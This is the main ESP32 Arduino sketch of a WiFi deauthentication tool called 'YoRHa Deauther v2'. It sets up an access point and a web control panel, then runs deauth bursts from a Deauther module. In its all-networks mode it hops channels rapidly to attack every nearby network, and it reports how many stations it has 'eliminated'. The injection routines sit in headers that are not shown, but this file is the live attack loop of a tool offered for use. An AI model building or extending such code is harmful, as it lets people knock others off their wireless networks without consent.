#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <SPIFFS.h>

#include "deauther.h"
#include "webinterface.h"
#include "configuration.h"
#include "definitions.h"

WiFiManager g_wifi;
Deauther g_deauther;
WebInterface g_web(&g_deauther, &g_wifi);

int g_channel = 1;
bool g_initialized = false;

void setup() {
    Serial.begin(115200);
    delay(500);

    Logger& log = Logger::instance();
    log.setLevel(Logger::LOG_DEBUG);
    log.info("=== YoRHa Deauther v2 ===");

    Configuration& cfg = Configuration::instance();
    cfg.load();
    log.info("AP: %s", cfg.getApSsid().c_str());

    if (!g_wifi.beginAP(cfg.getApSsid(), cfg.getApPassword())) {
        log.error("AP failed, trying defaults");
        if (!g_wifi.beginAP(AP_SSID, AP_PASS)) {
            log.crit("Cannot start AP, halting");
            return;
        }
    }

    g_wifi.scanNetworks();

    if (!g_web.begin(80)) {
        log.error("Web interface failed");
        return;
    }

#ifdef LED
    pinMode(LED, OUTPUT);
    digitalWrite(LED, HIGH);
    delay(200);
    digitalWrite(LED, LOW);
#endif

    log.info("Ready at http://%s", WiFi.softAPIP().toString().c_str());
    g_initialized = true;
}

void loop() {
    if (!g_initialized) {
        delay(1000);
        return;
    }

    g_web.handleClient();

    // Deauther periodic tasks (broadcast deauth bursts)
    g_deauther.loopTask();

    if (g_deauther.isAttacking()) {
        if (g_deauther.getAttackType() == ATTACK_ALL) {
            // Rapid channel hopping for all-networks mode
            if (g_channel > CHANNEL_MAX) g_channel = 1;
            esp_wifi_set_channel(g_channel, WIFI_SECOND_CHAN_NONE);
            g_channel++;
            delay(5);
        }
    }

    if (Serial.available()) {
        String cmd = Serial.readStringUntil('\n');
        cmd.trim();
        if (cmd == "scan") {
            g_wifi.scanNetworks();
        } else if (cmd == "stop") {
            g_deauther.stopAttack();
        } else if (cmd == "stats") {
            Logger::instance().info("Eliminated: %d | Attacking: %d",
                g_deauther.getEliminatedStations(), g_deauther.isAttacking());
        }
    }

    delay(1);
}
